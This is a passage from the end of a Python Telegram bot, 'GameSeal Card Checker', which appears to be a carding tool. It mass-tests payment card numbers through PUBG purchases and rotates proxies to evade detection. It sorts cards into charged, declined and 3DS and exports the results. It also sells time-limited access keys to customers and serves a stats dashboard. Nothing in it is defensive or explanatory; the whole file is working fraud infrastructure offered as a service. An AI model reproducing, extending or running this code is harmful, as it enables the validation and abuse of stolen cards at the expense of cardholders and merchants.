    st=r.get("status","UNKNOWN"); em=SE.get(st,"❓")
    raw=r.get("card","???"); parts=raw.split("|"); mk=mask_card(parts[0]) if parts else raw
    msg=f" — {r['message']}" if r.get("message") else ""
    return f"{em} `{mk}` → *{st}*{msg}"

# ═══════════════════════════════════════════════════════════════════════════════
# RATE LIMITER
# ═══════════════════════════════════════════════════════════════════════════════

_rate_log: dict[int,list[float]] = {}
_rate_limit = RATE_LIMIT_CARDS_MIN

def is_limited(uid:int)->bool:
    if _rate_limit==0: return False
    now=time.time(); recent=[t for t in _rate_log.get(uid,[]) if now-t<60]
    _rate_log[uid]=recent; return len(recent)>=_rate_limit

def record_rate(uid:int):
    if _rate_limit>0: _rate_log.setdefault(uid,[]).append(time.time())

# ═══════════════════════════════════════════════════════════════════════════════
# ADMIN HELPER
# ═══════════════════════════════════════════════════════════════════════════════

def is_admin(uid:int)->bool: return uid in ADMIN_IDS

def admin_required(func):
    async def w(upd,ctx):
        if not is_admin(upd.effective_user.id):
            await upd.message.reply_text("⛔ Admin only.")
            return ConversationHandler.END
        return await func(upd,ctx)
    return w

# ═══════════════════════════════════════════════════════════════════════════════
# USER STATE
# ═══════════════════════════════════════════════════════════════════════════════

user_states: dict[int,dict] = {}
ADD_CARD_WAITING=1; MSC_WAITING_CARDS=2; ADD_PROXY_WAITING=3

def st(uid:int)->dict: return user_states.setdefault(uid,{})

# ═══════════════════════════════════════════════════════════════════════════════
# MASS CHECK RUNNER
# ═══════════════════════════════════════════════════════════════════════════════

async def run_mass(upd:Update,ctx:ContextTypes.DEFAULT_TYPE,cards:list[dict]):
    uid=upd.effective_user.id; total=len(cards); wc=(total+WAVE_SIZE-1)//WAVE_SIZE
    pm=await upd.message.reply_text(f"📊 *Mass Check* · {total} cards · {proxy_count()} proxies · {wc} waves\n\n`████████████` 0/{total}",parse_mode=ParseMode.MARKDOWN)
    player_id=get_player_id(uid); results=[]; charged=declined=threeds=errors=0
    st_time=time.time(); nxt=0; cancelled=False
    for ws in range(0,total,WAVE_SIZE):
        if not st(uid).get("active",True): cancelled=True; break
        wave=cards[ws:ws+WAVE_SIZE]; we=min(ws+WAVE_SIZE,total)
        exe=ThreadPoolExecutor(max_workers=MAX_WORKERS)
        fu={exe.submit(check_card_with_retry,c,0,player_id):(nxt+i) for i,c in enumerate(wave)}
        for f in as_completed(fu):
            if not st(uid).get("active",True): exe.shutdown(wait=False); cancelled=True; break
            r=f.result(); idx=fu[f]; results.append((idx,r))
            if r["status"]=="CHARGED": charged+=1
            elif r["status"]=="DECLINED": declined+=1
            elif r["status"]=="3DS": threeds+=1
            else: errors+=1
        exe.shutdown(); nxt+=len(wave); done=nxt
        el=time.time()-st_time; rate=done/el if el>0 else 0; eta=(total-done)/rate if rate>0 else 0
        bl=12; fl=int(bl*done/total); bar="█"*fl+"░"*(bl-fl); wd=(ws//WAVE_SIZE)+1
        try: await pm.edit_text(f"📊 *Mass Check*\n`{bar}` {done}/{total} · Wave {wd}/{wc}\n✅ {charged} ❌ {declined} 🛡️ {threeds} ⚠️ {errors}\n⚡ {rate:.1f} c/s · ETA {eta:.0f}s",parse_mode=ParseMode.MARKDOWN)
        except: pass
        if we<total and not cancelled: await asyncio.sleep(WAVE_DELAY)
    if cancelled: await pm.edit_text("❌ Cancelled."); return
    results.sort(key=lambda x:x[0])
    us=st(uid); us["total_checks"]=us.get("total_checks",0)+total; us["charged"]=us.get("charged",0)+charged; us["declined"]=us.get("declined",0)+declined; us["threeds"]=us.get("threeds",0)+threeds; us["errors"]=us.get("errors",0)+errors
    ts=datetime.now().strftime("%Y%m%d_%H%M%S"); bf=RESULTS_DIR/f"{uid}_{ts}.txt"
    with open(bf,"w") as f:
        f.write(f"# GameSeal mass check — {datetime.now().isoformat()}\n# User: {uid} | Total: {total} | ✅ {charged} ❌ {declined} 🛡️ {threeds} ⚠️ {errors}\n\n")
        for _,r in results: f.write(f"{r['card']} → {r['status']}{' ('+r['message']+')' if r.get('message') else ''}\n")
    us["last_batch"]={"file":str(bf),"charged":charged,"declined":declined,"threeds":threeds,"errors":errors,"total":total}
    el=time.time()-st_time
    dl=[fmt_compact(r) for _,r in results]
    out=f"📊 *Mass Check Complete*\n┣ Time: {el:.1f}s · {total/el:.1f} c/s\n┣ Waves: {wc} · Proxies: {proxy_count()}\n┣ ✅ Charged: **{charged}**\n┣ ❌ Declined: **{declined}**\n┣ 🛡️ 3DS: **{threeds}**\n┣ ⚠️ Errors: **{errors}**\n┗ 📁 `{bf.name}`\n\n*Results:*\n"+"\n".join(dl)
    if len(out)>4000: out=out[:3997]+"..."
    await pm.edit_text(out,parse_mode=ParseMode.MARKDOWN)

# ═══════════════════════════════════════════════════════════════════════════════
# HANDLERS — basic
# ═══════════════════════════════════════════════════════════════════════════════

async def start(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    await upd.message.reply_text(
        f"🎮 *GameSeal Card Checker*  ·  Proxies: `{proxy_count()}` · Alive: `{alive_count()}`\n\n"
        f"• `/sc <card>` — Single check\n• `/addcard` — Load cards\n• `/msc` — Mass check\n"
        f"• `/addproxy` — Add proxies\n• `/proxycheck` — Test & clean proxies\n"
        f"• `/proxycount` — Proxy stats\n• `/redeem <key>` — Activate access\n"
        f"• `/mystats` — Your stats\n• `/cancel` — Cancel",
        parse_mode=ParseMode.MARKDOWN)

async def help_cmd(upd:Update,ctx:ContextTypes.DEFAULT_TYPE): await start(upd,ctx)

async def cancel(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    uid=upd.effective_user.id; s=st(uid)
    if s.get("active"): s["active"]=False; s.pop("mass_check",None); s.pop("pending_cards",None); await upd.message.reply_text("❌ Cancelled.")
    else: await upd.message.reply_text("Nothing to cancel.")

# ── /sc (single check, replaced /chk) ───────────────────────────────

@require_access
@proxy_guard
async def sc_cmd(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    uid=upd.effective_user.id
    if not ctx.args: await upd.message.reply_text("Usage: `/sc 4111111111111111|12|2026|123`",parse_mode=ParseMode.MARKDOWN); return
    card=validate_card(" ".join(ctx.args))
    if not card: await upd.message.reply_text("❌ *Invalid card.* Luhn/expiry/format.",parse_mode=ParseMode.MARKDOWN); return
    if is_limited(uid): await upd.message.reply_text(f"⏳ Rate limit ({_rate_limit}/min)."); return
    record_rate(uid)
    mk=mask_card(card["number"]); br=card_brand(card["number"])
    m=await upd.message.reply_text(f"🔍 `{mk}` ({br}) ...",parse_mode=ParseMode.MARKDOWN)
    loop=asyncio.get_event_loop(); pid=get_player_id(uid); r=await loop.run_in_executor(None,check_card_with_retry,card,0,pid)
    us=st(uid); us["total_checks"]=us.get("total_checks",0)+1
    if r["status"]=="CHARGED": us["charged"]=us.get("charged",0)+1
    elif r["status"]=="DECLINED": us["declined"]=us.get("declined",0)+1
    elif r["status"]=="3DS": us["threeds"]=us.get("threeds",0)+1
    else: us["errors"]=us.get("errors",0)+1
    await m.edit_text(fmt_detailed(r),parse_mode=ParseMode.MARKDOWN)

# ── /mystats ─────────────────────────────────────────────────────────

async def mystats(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    uid=upd.effective_user.id; rem=access_remaining(uid); s=st(uid)
    a=alive_count(); p=proxy_count()
    await upd.message.reply_text(
        "📊 *Your Stats*\n"
        + (f"┣ ⏱️ Access: `{rem}`\n" if rem else "")
        + f"┣ 🔗 Proxies: `{p}` (alive: `{a}`)\n"
        + f"┣ Total: {s.get('total_checks',0)}\n┣ ✅ Charged: {s.get('charged',0)}\n┣ ❌ Declined: {s.get('declined',0)}\n"
        + f"┣ 🛡️ 3DS: {s.get('threeds',0)}\n┣ ⚠️ Errors: {s.get('errors',0)}\n┗ Rate: {'Unlimited' if _rate_limit==0 else str(_rate_limit)+'/min'}",
        parse_mode=ParseMode.MARKDOWN)

# ── /redeem ──────────────────────────────────────────────────────────

async def redeem(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    uid=upd.effective_user.id
    if is_admin(uid) and ctx.args and len(ctx.args)>=2:
        try:
            d=int(ctx.args[-1]); key=generate_key(d)
            await upd.message.reply_text(f"🔑 *Key Generated*\n\n`{key}`\nDays: {d}",parse_mode=ParseMode.MARKDOWN)
        except: await upd.message.reply_text("Usage: `/redeem <key>` or admin: `/redeem <days>`",parse_mode=ParseMode.MARKDOWN)
        return
    if not ctx.args: await upd.message.reply_text(f"Usage: `/redeem GS-XXXX-XXXX-XXXX`\nPurchase: {CONTACT}",parse_mode=ParseMode.MARKDOWN); return
    ok,msg=redeem_key(" ".join(ctx.args),uid); await upd.message.reply_text(msg,parse_mode=ParseMode.MARKDOWN)

# ── /setid & /myid ───────────────────────────────────────────────────

async def setid_cmd(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    """Set your PUBG ID: /setid <player_id> or /setid default to reset."""
    uid=upd.effective_user.id
    if not ctx.args:
        current=get_player_id(uid)
        await upd.message.reply_text(
            f"🎮 *PUBG ID Settings*\n"
            f"┣ Your ID: `{current}`\n"
            f"┣ Default: `{DEFAULT_PUBG_ID}`\n"
            f"┗ `/setid <id>` to change · `/setid default` to reset",
            parse_mode=ParseMode.MARKDOWN)
        return
    pid=ctx.args[0].strip()
    if pid.lower()=="default":
        reset_player_id(uid)
        await upd.message.reply_text(f"✅ Reset to default: `{DEFAULT_PUBG_ID}`",parse_mode=ParseMode.MARKDOWN)
        return
    if not pid.isdigit() or len(pid)<5:
        await upd.message.reply_text("❌ Invalid Player ID. Must be numeric, 5+ digits.")
        return
    set_player_id(uid,pid)
    await upd.message.reply_text(f"✅ PUBG ID set to `{pid}`",parse_mode=ParseMode.MARKDOWN)

async def myid_cmd(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    """Show your current PUBG ID."""
    uid=upd.effective_user.id
    pid=get_player_id(uid)
    await upd.message.reply_text(f"🎮 Your PUBG ID: `{pid}`",parse_mode=ParseMode.MARKDOWN)

# ═══════════════════════════════════════════════════════════════════════════════
# HANDLERS — /addproxy
# ═══════════════════════════════════════════════════════════════════════════════

async def addproxy_start(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    reply=upd.message.reply_to_message
    if reply and reply.text:
        lines=[l.strip() for l in reply.text.split("\n") if l.strip()]
        added,invalid,tagged=add_proxies(lines); t=proxy_count()
        await upd.message.reply_text(f"✅ *Loaded {added} proxies* ⏭️ {invalid} invalid 🏷️ {tagged} tagged\n┗ Total: `{t}`",parse_mode=ParseMode.MARKDOWN)
        return ConversationHandler.END
    if reply and reply.document and reply.document.file_name and reply.document.file_name.endswith(".txt"):
        f=reply.document; tg=await f.get_file(); c=io.BytesIO(); await tg.download_to_memory(c)
        lines=[l.strip() for l in c.getvalue().decode("utf-8",errors="replace").split("\n") if l.strip()]
        added,invalid,tagged=add_proxies(lines); t=proxy_count()
        await upd.message.reply_text(f"✅ *Loaded {added} proxies from file* ⏭️ {invalid} 🏷️ {tagged} tagged\n┗ Total: `{t}`",parse_mode=ParseMode.MARKDOWN)
        return ConversationHandler.END
    await upd.message.reply_text(
        "🌐 Send proxies (one per line) or upload `.txt`.\n\n"
        "• `http://user:pass@1.2.3.4:8080`\n• `socks5://1.2.3.4:1080`\n• `1.2.3.4:3128`\n• `1.2.3.4:8080:user:pass`\n\n"
        "Tags: `proxy_url US,RESIDENTIAL`\n\nReply to a proxy list with `/addproxy` for instant load.\n/cancel to exit.",
        parse_mode=ParseMode.MARKDOWN)
    return ADD_PROXY_WAITING

async def addproxy_text(upd:Update,ctx:ContextTypes.DEFAULT_TYPE): return await _proc_proxy(upd)
async def addproxy_file(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    f=upd.message.document
    if not f.file_name or not f.file_name.endswith(".txt"): await upd.message.reply_text("⚠️ Send `.txt`."); return ADD_PROXY_WAITING
    tg=await f.get_file(); c=io.BytesIO(); await tg.download_to_memory(c)
    upd.message.text=c.getvalue().decode("utf-8",errors="replace")
    return await _proc_proxy(upd)

async def _proc_proxy(upd:Update)->int:
    lines=[l.strip() for l in (upd.message.text or "").split("\n") if l.strip()]
    added,invalid,tagged=add_proxies(lines); t=proxy_count()
    px=load_proxies()[:5]; prev="\n".join(f"`{p['url']}` {'🏷️ '+','.join(p['tags']) if p['tags'] else ''}" for p in px)
    if t>5: prev+=f"\n... +{t-5}"
    await upd.message.reply_text(f"✅ *Loaded {added} proxies* ⏭️ {invalid} 🏷️ {tagged} tagged\n┣ Total: `{t}` alive: `{alive_count()}`\n┗ {prev}",parse_mode=ParseMode.MARKDOWN)
    return ConversationHandler.END

async def addproxy_cancel(upd:Update,ctx:ContextTypes.DEFAULT_TYPE): await upd.message.reply_text("❌"); return ConversationHandler.END

# ── /proxycheck ──────────────────────────────────────────────────────

@admin_required
async def proxycheck(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    proxies=load_proxies()
    if not proxies: await upd.message.reply_text("No proxies to check."); return
    total=len(proxies)
    msg=await upd.message.reply_text(f"🔍 Testing {total} proxies...",parse_mode=ParseMode.MARKDOWN)
    alive=dead=0
    alive_list=[]; dead_list=[]
    loop=asyncio.get_event_loop()
    with ThreadPoolExecutor(max_workers=10) as exe:
        fu={exe.submit(test_single_proxy,p["url"]):p for p in proxies}
        for f in as_completed(fu):
            p=fu[f]; ok=f.result()
            mark_proxy_alive(p["url"],ok)
            if ok: alive+=1; alive_list.append(p["url"])
            else: dead+=1; dead_list.append(p["url"])
    prev_a="\n".join(f"✅ `{u.split('@')[-1].split(':')[0]}`" for u in alive_list[:5])
    prev_d="\n".join(f"❌ `{u.split('@')[-1].split(':')[0]}`" for u in dead_list[:5])
    out=(f"🔍 *Proxy Check Complete*\n┣ ✅ Alive: `{alive}`\n┣ ❌ Dead: `{dead}`\n┗ 🗑️ Dead auto-removed\n\n"
         + (f"*Alive:*\n{prev_a}\n" if prev_a else "")
         + (f"\n*Dead:*\n{prev_d}" if prev_d else ""))
    if len(out)>4000: out=out[:3997]+"..."
    # Remove dead proxies
    save_proxies([p for p in load_proxies() if p.get("alive",True)])
    await msg.edit_text(out,parse_mode=ParseMode.MARKDOWN)

# ── /proxycount ──────────────────────────────────────────────────────

@admin_required
async def proxycount(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    px=load_proxies(); t=len(px); a=alive_count()
    if not px: await upd.message.reply_text("No proxies."); return
    total_uses=sum(p.get("total_uses",0) for p in px)
    charged=sum(p.get("charged_count",0) for p in px)
    declined=sum(p.get("declined_count",0) for p in px)
    errors=sum(p.get("error_count",0) for p in px)
    lines=[f"🌐 *Proxy Stats*",f"┣ Total: `{t}`  ·  Alive: `{a}`  ·  Dead: `{t-a}`",f"┣ Total uses: {total_uses}",f"┣ ✅ Charged: {charged}",f"┣ ❌ Declined: {declined}",f"┣ ⚠️ Errors: {errors}",f""]
    # Per-proxy table (top 10 by use)
    lines.append("*Top proxies:*")
    for p in sorted(px,key=lambda x:x.get("total_uses",0),reverse=True)[:10]:
        u=p["url"]; h=u.split("@")[-1].split(":")[0] if "@" in u else u.split("://")[-1].split(":")[0]
        alive_icon="✅" if p.get("alive",True) else "❌"
        tags=f"🏷️{','.join(p['tags'])}" if p.get("tags") else ""
        lines.append(f"{alive_icon} `{h}` → uses:{p.get('total_uses',0)} ✅{p.get('charged_count',0)} ❌{p.get('declined_count',0)} ⚠️{p.get('error_count',0)} {tags}")
    out="\n".join(lines)
    if len(out)>4000: out=out[:3997]+"..."
    await upd.message.reply_text(out,parse_mode=ParseMode.MARKDOWN)

# ═══════════════════════════════════════════════════════════════════════════════
# HANDLERS — /addcard
# ═══════════════════════════════════════════════════════════════════════════════

@require_access
@proxy_guard
async def ac_start(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    await upd.message.reply_text("📥 Send `.txt` or paste cards.\n/cancel.",parse_mode=ParseMode.MARKDOWN); return ADD_CARD_WAITING
@require_access
@proxy_guard
async def ac_text(upd:Update,ctx:ContextTypes.DEFAULT_TYPE): return await _proc_cards(upd)
@require_access
@proxy_guard
async def ac_file(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    f=upd.message.document
    if not f.file_name or not f.file_name.endswith(".txt"): await upd.message.reply_text("⚠️ `.txt`"); return ADD_CARD_WAITING
    tg=await f.get_file(); c=io.BytesIO(); await tg.download_to_memory(c)
    upd.message.text=c.getvalue().decode("utf-8",errors="replace")
    return await _proc_cards(upd)

async def _proc_cards(upd:Update)->int:
    uid=upd.effective_user.id; lines=[l.strip() for l in (upd.message.text or "").split("\n") if l.strip()]
    valid=[c for l in lines if (c:=validate_card(l))]; invalid=len(lines)-len(valid)
    if not valid: await upd.message.reply_text("❌ No valid cards."); return ADD_CARD_WAITING
    s=st(uid); s["pending_cards"]=valid; s["active"]=True
    prev="\n".join(f"  {i+1}. `{mask_card(c['number'])}` ({c['month']}/{c['year'][2:]})" for i,c in enumerate(valid[:5]))
    if len(valid)>5: prev+=f"\n  ... +{len(valid)-5}"
    conf=await upd.message.reply_text(f"✅ *{len(valid)} cards* ⏭️ {invalid} invalid\n\n{prev}\n\n👉 *Reply with* `/msc` *to start.*",parse_mode=ParseMode.MARKDOWN)
    s["pending_msg_id"]=conf.message_id; return ConversationHandler.END

# ═══════════════════════════════════════════════════════════════════════════════
# HANDLERS — /msc
# ═══════════════════════════════════════════════════════════════════════════════

@require_access
@proxy_guard
@session_guard
async def msc_entry(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    uid=upd.effective_user.id; s=st(uid); reply=upd.message.reply_to_message
    if reply and s.get("pending_cards") and s.get("pending_msg_id") and reply.message_id==s["pending_msg_id"]:
        cards=s.pop("pending_cards"); s.pop("pending_msg_id",None); await run_mass(upd,ctx,cards); return ConversationHandler.END
    if reply and s.get("pending_cards"): cards=s.pop("pending_cards"); s.pop("pending_msg_id",None); await run_mass(upd,ctx,cards); return ConversationHandler.END
    if s.get("pending_cards"): cards=s.pop("pending_cards"); s.pop("pending_msg_id",None); await run_mass(upd,ctx,cards); return ConversationHandler.END
    s["mass_check"]=True; s["active"]=True
    await upd.message.reply_text("📥 Send cards or /addcard.\n/cancel.",parse_mode=ParseMode.MARKDOWN); return MSC_WAITING_CARDS

@require_access
@proxy_guard
@session_guard
async def msc_recv(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    valid=[c for l in (upd.message.text or "").split("\n") if (c:=validate_card(l.strip()))]
    if not valid: await upd.message.reply_text("❌ No valid cards."); return MSC_WAITING_CARDS
    st(upd.effective_user.id)["active"]=True; await run_mass(upd,ctx,valid); return ConversationHandler.END

# ═══════════════════════════════════════════════════════════════════════════════
# ADMIN COMMANDS
# ═══════════════════════════════════════════════════════════════════════════════

@admin_required
async def setrate(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    global _rate_limit
    if not ctx.args: await upd.message.reply_text(f"Current: {_rate_limit}/min. `/setrate <N>`",parse_mode=ParseMode.MARKDOWN); return
    try:
        n=int(ctx.args[0])
        if n<0: raise ValueError
        _rate_limit=n; await upd.message.reply_text(f"✅ Rate limit → {_rate_limit}/min {'(disabled)' if n==0 else ''}.")
    except: await upd.message.reply_text("Usage: `/setrate <N>` (N>=0)",parse_mode=ParseMode.MARKDOWN)

@admin_required
async def results(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    if not user_states: await upd.message.reply_text("No activity."); return
    lines=["📊 *All Users*",""]
    for uid,s in user_states.items():
        t=s.get("total_checks",0)
        if t==0 and not s.get("last_batch"): continue
        rem=access_remaining(int(uid)) if str(uid).isdigit() else "?"
        lines.append(f"👤 `{uid}` ⏱️ {rem}")
        lines.append(f"   Total: {t} ✅ {s.get('charged',0)} ❌ {s.get('declined',0)} 🛡️ {s.get('threeds',0)} ⚠️ {s.get('errors',0)}")
        lb=s.get("last_batch")
        if lb: lines.append(f"   Last: {lb['total']} ✅ {lb['charged']} ❌ {lb['declined']}")
    out="\n".join(lines)
    if len(out)>4000: out=out[:3997]+"..."
    await upd.message.reply_text(out,parse_mode=ParseMode.MARKDOWN)

@admin_required
async def export(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    files=list(RESULTS_DIR.glob("*.txt"))
    if not files: await upd.message.reply_text("No files."); return
    buf=io.StringIO(); w=csv.writer(buf); w.writerow(["user_id","card","status","message","batch_ts"])
    for fp in sorted(files):
        p=fp.stem.split("_",1); uid_p=p[0] if p else "?"; ts_p=p[1] if len(p)>1 else "?"
        with open(fp) as f:
            for line in f:
                line=line.strip()
                if line.startswith("#") or not line: continue
                m=re.match(r"(\S+)\s+→\s+(\S+)(?:\s+\((.+)\))?",line)
                if m: w.writerow([uid_p,m.group(1),m.group(2),m.group(3) or "",ts_p])
    await upd.message.reply_document(document=io.BytesIO(buf.getvalue().encode()),filename=f"gameseal_export_{datetime.now().strftime('%Y%m%d_%H%M%S')}.csv",caption="📊 Exported")

@admin_required
async def genkey(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    if not ctx.args: await upd.message.reply_text("Usage: `/genkey <days>` or `/genkey <days> <count>`",parse_mode=ParseMode.MARKDOWN); return
    try:
        d=int(ctx.args[0]); c=int(ctx.args[1]) if len(ctx.args)>1 else 1
        if d<1 or c<1 or c>50: raise ValueError
        keys=[generate_key(d) for _ in range(c)]
        await upd.message.reply_text(f"🔑 *{c} Key{'s' if c>1 else ''}* · {d}d\n\n"+"\n".join(f"`{k}`" for k in keys),parse_mode=ParseMode.MARKDOWN)
    except: await upd.message.reply_text("Usage: `/genkey <days>` or `/genkey <days> <count>`",parse_mode=ParseMode.MARKDOWN)

@admin_required
async def adduser(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    if not ctx.args or len(ctx.args)<2: await upd.message.reply_text("Usage: `/adduser <id> <days>`",parse_mode=ParseMode.MARKDOWN); return
    try:
        u=int(ctx.args[0]); d=int(ctx.args[1]); e=grant_access(u,d)
        await upd.message.reply_text(f"✅ `{u}` → {d}d → {e.strftime('%Y-%m-%d %H:%M UTC')}",parse_mode=ParseMode.MARKDOWN)
    except: await upd.message.reply_text("Usage: `/adduser <id> <days>`",parse_mode=ParseMode.MARKDOWN)

@admin_required
async def keys_list(upd:Update,ctx:ContextTypes.DEFAULT_TYPE):
    keys=load_keys()
    if not keys: await upd.message.reply_text("No keys."); return
    lines=["🔑 *Keys*",""]
    for k,data in sorted(keys.items(),key=lambda x:x[1]["created"],reverse=True)[:30]:
        st="✨ unused" if not data["redeemed_by"] else f"→ `{data['redeemed_by']}`"
        lines.append(f"`{k}` · {data['days']}d · {st}")
    out="\n".join(lines)
    if len(out)>4000: out=out[:3997]+"..."
    await upd.message.reply_text(out,parse_mode=ParseMode.MARKDOWN)

@admin_required
async def delproxy(upd:Update,ctx:ContextTypes.DEFAULT_TYPE): clear_proxies(); await upd.message.reply_text("🗑️ All proxies cleared.")

# ═══════════════════════════════════════════════════════════════════════════════
# WEB DASHBOARD
# ═══════════════════════════════════════════════════════════════════════════════

def _dash_stats() -> dict:
    px=load_proxies(); total_p=len(px); alive_p=sum(1 for p in px if p.get("alive",True))
    total_u=sum(p.get("total_uses",0) for p in px)
    charged=sum(p.get("charged_count",0) for p in px)
    declined=sum(p.get("declined_count",0) for p in px)
    errors=sum(p.get("error_count",0) for p in px)
    tagged=sum(1 for p in px if p.get("tags"))
    all_users=load_access(); user_count=len(all_users)
    with _session_lock:
        active_slots=list(_active_sessions)
    return {"proxies":{"total":total_p,"alive":alive_p,"dead":total_p-alive_p,"tagged":tagged,"uses":total_u,"charged":charged,"declined":declined,"errors":errors},
            "users":{"total":user_count,"active_sessions":active_slots,"max_concurrent":MAX_CONCURRENT_USERS},
            "config":{"rate_limit":_rate_limit,"wave_size":WAVE_SIZE,"retry_max":RETRY_MAX}}

class DashHandler(BaseHTTPRequestHandler):
    def do_GET(self):
        if self.path=="/api/stats":
            self.send_response(200); self.send_header("Content-Type","application/json"); self.end_headers()
            self.wfile.write(json.dumps(_dash_stats(),indent=2).encode())
            return
        self.send_response(200); self.send_header("Content-Type","text/html; charset=utf-8"); self.end_headers()
        self.wfile.write(self._page().encode())

    def _page(self) -> str:
        s=_dash_stats()
        px=load_proxies()[:20]
        active_html="".join(f"<span class='badge'>{u}</span> " for u in s["users"]["active_sessions"])
        proxy_rows="".join(
            f"<tr><td>{'✅' if p.get('alive',True) else '❌'}</td>"
            f"<td>{html.escape(p['url'].split('@')[-1].split(':')[0])}</td>"
            f"<td>{','.join(p.get('tags',[])) or '—'}</td>"
            f"<td>{p.get('total_uses',0)}</td>"
            f"<td>✅{p.get('charged_count',0)} ❌{p.get('declined_count',0)} ⚠️{p.get('error_count',0)}</td></tr>"
            for p in sorted(px,key=lambda x:x.get("total_uses",0),reverse=True)
        )
        return f"""<!DOCTYPE html><html lang="en"><head><meta charset="UTF-8"><meta name="viewport" content="width=device-width,initial-scale=1">
<title>GameSeal Bot Dashboard</title>
<style>
*{{margin:0;padding:0;box-sizing:border-box}}body{{font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',Roboto,sans-serif;background:#0d1117;color:#c9d1d9;padding:20px}}
h1,h2,h3{{color:#f0f6fc}}h2{{margin:24px 0 12px;border-bottom:1px solid #30363d;padding-bottom:8px}}
.card{{background:#161b22;border:1px solid #30363d;border-radius:8px;padding:16px;margin:8px 0}}
.grid{{display:grid;grid-template-columns:repeat(auto-fit,minmax(180px,1fr));gap:12px}}
.stat{{text-align:center}} .stat .num{{font-size:28px;font-weight:700;color:#58a6ff}} .stat .label{{font-size:12px;color:#8b949e;text-transform:uppercase}}
.badge{{display:inline-block;background:#1f6feb;color:#fff;border-radius:12px;padding:2px 10px;font-size:12px;margin:2px}}
table{{width:100%;border-collapse:collapse;margin-top:8px}} th,td{{padding:8px 12px;text-align:left;border-bottom:1px solid #30363d;font-size:13px}}
th{{color:#8b949e;font-weight:600}} tr:hover{{background:#1c2128}}
.green{{color:#3fb950}} .red{{color:#f85149}} .yellow{{color:#d29922}}
.footer{{margin-top:24px;font-size:12px;color:#484f58;text-align:center}}
</style>
</head><body>
<h1>🎮 GameSeal Bot</h1>
<div class="grid">
<div class="card stat"><div class="num green">{s['proxies']['alive']}</div><div class="label">Alive Proxies</div></div>
<div class="card stat"><div class="num">{s['proxies']['total']}</div><div class="label">Total Proxies</div></div>
<div class="card stat"><div class="num yellow">{s['proxies']['charged']}</div><div class="label">Charged</div></div>
<div class="card stat"><div class="num">{s['users']['total']}</div><div class="label">Users</div></div>
</div>
<div class="card">
<h3>📊 Stats</h3>
<p>Total uses: <strong>{s['proxies']['uses']}</strong> · ✅ Charged: <strong class="green">{s['proxies']['charged']}</strong> · ❌ Declined: <strong class="red">{s['proxies']['declined']}</strong> · ⚠️ Errors: <strong class="yellow">{s['proxies']['errors']}</strong></p>
<p>Tagged proxies: {s['proxies']['tagged']} · Active sessions: {active_html if active_html else '<em>none</em>'} · Max concurrent: {s['users']['max_concurrent']}</p>
</div>
<div class="card">
<h3>🌐 Proxies (top 20)</h3>
<table><thead><tr><th></th><th>Host</th><th>Tags</th><th>Uses</th><th>Stats</th></tr></thead>
<tbody>{proxy_rows if proxy_rows else '<tr><td colspan="5">No proxies</td></tr>'}</tbody></table>
</div>
<div class="footer">GameSeal Bot v5 — <span id="ts"></span></div>
<script>document.getElementById('ts').textContent=new Date().toLocaleString();</script>
</body></html>"""

def start_dashboard():
    if DASHBOARD_PORT==0: return
    server=HTTPServer((DASHBOARD_HOST,DASHBOARD_PORT),DashHandler)
    logger.info(f"Dashboard → http://{DASHBOARD_HOST}:{DASHBOARD_PORT}")
    server.serve_forever()

# ═══════════════════════════════════════════════════════════════════════════════
# MAIN
# ═══════════════════════════════════════════════════════════════════════════════

def main():
    # Start dashboard in background thread
    if DASHBOARD_PORT>0:
        t=threading.Thread(target=start_dashboard,daemon=True)
        t.start()

    app=Application.builder().token(BOT_TOKEN).build()

    # User commands
    app.add_handler(CommandHandler("start",start))
    app.add_handler(CommandHandler("help",help_cmd))
    app.add_handler(CommandHandler("cancel",cancel))
    app.add_handler(CommandHandler("sc",sc_cmd))
    app.add_handler(CommandHandler("mystats",mystats))
    app.add_handler(CommandHandler("redeem",redeem))
    app.add_handler(CommandHandler("setid",setid_cmd))
    app.add_handler(CommandHandler("myid",myid_cmd))

    # Admin commands
    app.add_handler(CommandHandler("setrate",setrate))
    app.add_handler(CommandHandler("results",results))
    app.add_handler(CommandHandler("export",export))
    app.add_handler(CommandHandler("genkey",genkey))
    app.add_handler(CommandHandler("adduser",adduser))
    app.add_handler(CommandHandler("keys",keys_list))
    app.add_handler(CommandHandler("proxycheck",proxycheck))
    app.add_handler(CommandHandler("proxycount",proxycount))
    app.add_handler(CommandHandler("delproxy",delproxy))

    # /addproxy conversation
    app.add_handler(ConversationHandler(entry_points=[CommandHandler("addproxy",addproxy_start)],states={ADD_PROXY_WAITING:[MessageHandler(filters.TEXT&~filters.COMMAND,addproxy_text),MessageHandler(filters.Document.ALL,addproxy_file)]},fallbacks=[CommandHandler("cancel",addproxy_cancel)],conversation_timeout=300))
    # /addcard conversation
    app.add_handler(ConversationHandler(entry_points=[CommandHandler("addcard",ac_start)],states={ADD_CARD_WAITING:[MessageHandler(filters.TEXT&~filters.COMMAND,ac_text),MessageHandler(filters.Document.ALL,ac_file)]},fallbacks=[CommandHandler("cancel",cancel)],conversation_timeout=300))
    # /msc conversation
    app.add_handler(ConversationHandler(entry_points=[CommandHandler("msc",msc_entry)],states={MSC_WAITING_CARDS:[MessageHandler(filters.TEXT&~filters.COMMAND,msc_recv)]},fallbacks=[CommandHandler("cancel",cancel),CommandHandler("msc",msc_entry)],conversation_timeout=300))

    logger.info(f"Bot v5 starting — proxies: {proxy_count()} alive: {alive_count()}")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__=="__main__":
    main()
